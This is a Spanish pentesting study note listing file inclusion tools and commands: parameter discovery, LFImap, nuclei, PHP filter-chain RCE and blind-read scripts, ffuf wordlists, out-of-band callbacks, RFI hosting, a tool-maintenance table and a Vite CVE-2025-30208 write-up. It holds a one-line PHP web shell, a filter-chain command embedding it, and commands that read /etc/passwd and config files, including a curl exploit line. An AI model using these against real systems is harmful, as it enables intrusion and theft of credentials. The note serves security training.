---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - Pentesting/Explotacion
  - File-Inclusion
  - Tipo/Arsenal
Descripción: "Herramientas del ciclo completo: descubrimiento de parámetros, detección, explotación con filter chains, lectura ciega y hosting del payload"
Fecha de actualización: 2026-12-29
Nota previa: "[[14 - Prevención de File Inclusion]]"
Nota siguiente: "[[16 - Playbook de File Inclusion]]"
Area: "[[File Inclusion.base|File Inclusion]]"
---

Inventario de las herramientas que cubren el ciclo completo de file inclusion: descubrimiento de parámetros → [[11 - Detección y fuzzing automatizado|detección]] → explotación (RCE y lectura ciega) → [[12 - Evasión de WAF y restricciones del servidor|evasión]] → hosting para RFI. <mark style="background: #FFB8EBA6;">El testing manual sigue ganando en casos con WAF o configuración rara</mark>; las herramientas ahorran tiempo en los triviales. Estado de mantenimiento verificado a 2026.

# Descubrimiento de parámetros

```shell-session
# Arjun (Python 3) — GET/POST/JSON/headers; el valor está en su diccionario
$ arjun -u "http://target/index.php"
$ arjun -u "http://target/api/v1/page" -m JSON
$ arjun -u "http://target/page.php" --headers "Cookie: session=abc123"

# x8 (Rust) — más rápido; compara código, tamaño y reflejos de la respuesta
$ x8 -u "http://target/page.php" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt
```

# Detección y explotación automatizada

**LFImap** ([hansmach1ne/LFImap](https://github.com/hansmach1ne/LFImap), Python 3) es el todo-en-uno de referencia: prueba traversal, wrappers (`php://filter`, `data://`, `expect://`, `input://`), log poisoning, `/proc/self/*` y RFI en un solo binario.

```shell-session
$ pip3 install lfimap
$ lfimap -u "http://target/index.php?lang=test" -a            # all attacks
$ lfimap -u "http://target/page.php?file=test" --cookie "session=abc123" -a
$ lfimap -u "http://target/page.php?file=test" --lfi --os linux   # solo LFI
$ lfimap -u "http://target/page.php" -p "file=test" --post -a
```

```shell-session
# nuclei (Go) — scanning masivo con templates LFI/CVE
$ nuclei -u http://target -tags lfi,path-traversal
$ nuclei -l targets.txt -tags lfi,path-traversal -o lfi.txt
$ nuclei -u http://target -id CVE-2025-30208           # Vite arbitrary file read
```

# LFI → RCE y lectura ciega (Synacktiv / Ambionics)

La tríada que convierte una LFI moderna en RCE o en lectura de ficheros sin salida (detalle conceptual en [[06 - PHP wrappers II - RCE y filter chains|filter chains]]):

```shell-session
# RCE sin upload ni allow_url_include — genera la cadena php://filter
$ python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'
# (pegar la salida en el parámetro vulnerable y añadir &cmd=id)

# Lectura de ficheros en LFI CIEGA (error-based oracle)
$ python3 filters_chain_oracle_exploit.py \
    --target "http://target/index.php" --file "/etc/passwd" --parameter "lang"
$ python3 filters_chain_oracle_exploit.py \
    --target "http://target/index.php" --file "/var/www/html/config.php" \
    --parameter "lang" --verb POST

# wrapwrap — prefijo/sufijo arbitrario al fichero incluido (sinks que parsean JSON/XML)
$ python3 wrapwrap.py /etc/passwd '{"file":"' '"}' 2048
```

Repos: [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) · [php_filter_chains_oracle_exploit](https://github.com/synacktiv/php_filter_chains_oracle_exploit) · [wrapwrap](https://github.com/ambionics/wrapwrap) — todos Python 3, activos.

# Fuzzing y wordlists

```shell-session
# Parámetro vulnerable
$ ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
    -u 'http://target/index.php?FUZZ=../../../../etc/passwd' -mc 200 -fs 0

# Payloads LFI sobre un parámetro
$ ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ \
    -u 'http://target/index.php?language=FUZZ' -fs 2287

# Webroot (para localizar uploads por ruta absoluta)
$ ffuf -w /usr/share/seclists/Discovery/Web-Content/default-web-root-directory-linux.txt:FUZZ \
    -u 'http://target/index.php?language=../../../../FUZZ/index.php' -fs 2287
```

| Wordlist | Ruta | Uso |
| - | - | - |
| `LFI-Jhaddix.txt` | `Fuzzing/LFI/` | Payloads LFI con bypasses y ficheros comunes |
| `default-web-root-directory-linux.txt` | `Discovery/Web-Content/` | Webroots Linux para ruta absoluta |
| `default-web-root-directory-windows.txt` | `Discovery/Web-Content/` | Webroots Windows |
| `burp-parameter-names.txt` | `Discovery/Web-Content/` | Parameter discovery |
| `LFI-WordList-Linux` / `-Windows` | [DragonJAR](https://github.com/DragonJAR/Security-Wordlist) | Logs/config, más preciso (no en SecLists) |

`feroxbuster` (Rust) complementa para *content discovery* recursivo previo a la fase LFI.

# Detección OOB (blind RFI / SSRF)

```shell-session
# interactsh — alternativa open-source a Burp Collaborator (DNS/HTTP/SMTP/LDAP)
$ interactsh-client -server oast.pro
# Inyectar: ?url=http://<subdominio>.oast.pro/x  → si el server llama, confirmado
```

Extensiones **Burp/Caido** útiles: `Param Miner` (parámetros ocultos), `Backslash Powered Scanner` (sinks no convencionales, template injection), `Collaborator Everywhere` / `Taborator` (callbacks OOB en todos los parámetros).

# Hosting para RFI

```shell-session
$ python3 -m http.server 80                              # HTTP simple
$ updog -p 80                                            # HTTP con upload (abandonado; si no, python http.server)
$ python3 -m pyftpdlib -p 21 -w                          # FTP (ftp://)
$ impacket-smbserver share $(pwd) -smb2support           # SMB UNC (Windows, sin allow_url_include)
```

Web shell mínimo a alojar: `<?php system($_GET['cmd']); ?>`. Para reverse shell tras RCE, ver [[01 - Explotación básica - web shells y reverse shells|web shells y reverse shells]] del módulo File Upload.

# Estado real del arsenal, verificado

<mark style="background: #FF5582A6;">El error habitual al juzgar una herramienta ofensiva es confundir "sin commits" con "no sirve"</mark>. Un generador de 200 líneas que produce una cadena `php://filter` correcta no necesita mantenimiento; un escáner que habla con servidores que cambian, sí. Por eso la tabla separa las dos cosas.

Datos de `pushed_at` consultados contra la API de GitHub el **2026-12-15**:

| Herramienta | Último push | Archivada | Veredicto |
| - | - | :-: | - |
| `interactsh` | 2026-12-13 | No | Activa de verdad, y es infraestructura: importa que lo esté |
| **`fimap` v2.0** | **2026-07-12** | No | <mark style="background: #FF5582A6;">**Revivida**: ver aviso abajo</mark> |
| `liffy` | 2026-05-12 | No | Trabajo real de funcionalidad en mayo de 2026 |
| `Arjun` | 2025-02-20 | No | Funcional; el diccionario es lo que aporta |
| `LFImap` | 2024-12-31 | No | Funcional, pero dos años sin tocar: verifica sus hallazgos |
| `wrapwrap` | 2024-10-08 | No | Script de un solo propósito: la fecha no importa |
| `x8` | 2024-09-08 | No | Idem; sigue siendo el más rápido para descubrir parámetros |
| `php_filter_chains_oracle_exploit` | 2024-06-02 | No | Script de propósito único |
| `php_filter_chain_generator` | **2023-01-23** | No | <mark style="background: #FFB8EBA6;">Casi cuatro años sin un push y sigue siendo el estándar</mark>: genera una cadena determinista, no habla con nadie |
| `dotdotpwn` | 2022-09-28 | No | Legado. Útil solo por sus módulos no-HTTP (FTP, TFTP) |
| `LFISuite` | 2022-04-13 | No | Python 2. No usar |
| `kadimus` | 2020-08-17 | **Sí** | Archivada por su autor. No usar |

> [!warning]+ Corrección: `fimap` ya no es la herramienta Python 2 de los tutoriales
> Las guías —y una versión anterior de esta nota— la dan por muerta. <mark style="background: #FF5582A6;">Su README dice literalmente *"fimap v2.0 is a full Python 3 rewrite"*</mark>, declara como requisitos *"Python 3.10+, httpx, pyyaml, beautifulsoup4, paramiko"*, y su `requirements.txt` lo confirma (`httpx>=0.24`, `pyyaml>=6.0`, `beautifulsoup4>=4.12`, `paramiko>=3.0`). El repositorio no contiene ya ningún `fimap.py`: se ejecuta como paquete.
>
> La reescritura llegó en una ráfaga de cinco commits el **2026-07-12** que añadieron módulos de `/proc/self/environ`, `/proc/self/fd`, la carrera de `phpinfo`, manejo de wrappers PHP, el bypass de barra-punto, inyección en la cabecera `Authorization` para *log poisoning* y 66 rutas de log en su `config/generic.yaml`.
>
> Dos matices antes de confiarle una auditoría: <mark style="background: #FFB8EBA6;">toda esa actividad es una única ráfaga de cuarenta minutos y no ha habido nada desde entonces</mark>, y uno de esos commits deja constancia de un `was_callback_received()` **sin implementar**, así que su detección OOB está a medias. Úsala, pero valida lo que reporte.
>
> La conclusión general es la regla, no la excepción: **comprueba el estado de una herramienta antes de descartarla por lo que decía un tutorial de hace tres años** — y también antes de darla por buena.

> [!example]+ `CVE-2025-30208`: lectura arbitraria en el servidor de desarrollo de Vite
> Es el ejemplo moderno perfecto de que la lectura de ficheros ya no es solo un problema de PHP, y de que la causa raíz sigue siendo la **normalización inconsistente** ([[02 - Bypasses de filtros - traversal, encoding y normalización|igual que en los filtros]]).
>
> - **Paquete**: `vite` (npm). **Severidad**: Moderate, CVSS 3.1 **5.3** `AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:N/A:N`. **CWE-200** y **CWE-284**. Avisos: `GHSA-x574-m823-4x7w`, publicado el 2025-03-24.
> - **Mecanismo**: añadir `?raw??` o `?import&raw??` a una URL `@fs` sortea la lista de permitidos de `server.fs.deny`. <mark style="background: #FFB86CA6;">El motivo es que los separadores finales se recortan en varios sitios del código pero las expresiones regulares que procesan la *query string* no lo contemplan</mark> — la misma clase de fallo que un `..;/` ante un proxy.
> - **Afectadas**: `>= 6.2.0 < 6.2.3`, `>= 6.1.0 < 6.1.2`, `>= 6.0.0 < 6.0.12`, `>= 5.0.0 < 5.4.15` y `< 4.5.10`. **Parcheadas**: 6.2.3, 6.1.2, 6.0.12, 5.4.15 y 4.5.10.
> - **Condición indispensable**: solo afecta a quien expone el servidor de **desarrollo** a la red (`--host` o `server.host`). <mark style="background: #8000E1A6;">Y eso es justo lo que se encuentra en un entorno de *staging* mal desplegado</mark>, que es donde hay que buscarlo.
>
> ```shell-session
> $ curl "https://target:5173/@fs/etc/passwd?import&raw??"
> ```

> [!info]+ Fuentes
> - [LFImap](https://github.com/hansmach1ne/LFImap) · [Synacktiv — filter chains](https://github.com/synacktiv/php_filter_chain_generator) · [Ambionics — wrapwrap](https://github.com/ambionics/wrapwrap)
> - [ffuf](https://github.com/ffuf/ffuf) · [Arjun](https://github.com/s0md3v/Arjun) · [x8](https://github.com/Sh1Yo/x8) · [nuclei-templates](https://github.com/projectdiscovery/nuclei-templates) · [interactsh](https://github.com/projectdiscovery/interactsh)
> - [SecLists — Fuzzing/LFI](https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI)
> - Estado de cada repositorio (`pushed_at`, `archived`) vía la API de GitHub, consultada el 2026-12-15; `fimap` v2.0 según su [README](https://github.com/kurobeats/fimap) y su `requirements.txt`
> - [GHSA-x574-m823-4x7w / CVE-2025-30208](https://github.com/advisories/GHSA-x574-m823-4x7w) — Vite, `?raw??` y `server.fs.deny`

Con el arsenal cierra el sub-tema de File Inclusion. La MOC del tema agrupa todas las notas: [[File Inclusion.base|File Inclusion]].

> [!info]+ El procedimiento completo
> El orden de uso y cuándo cada una deja de aportar: [[16 - Playbook de File Inclusion]].
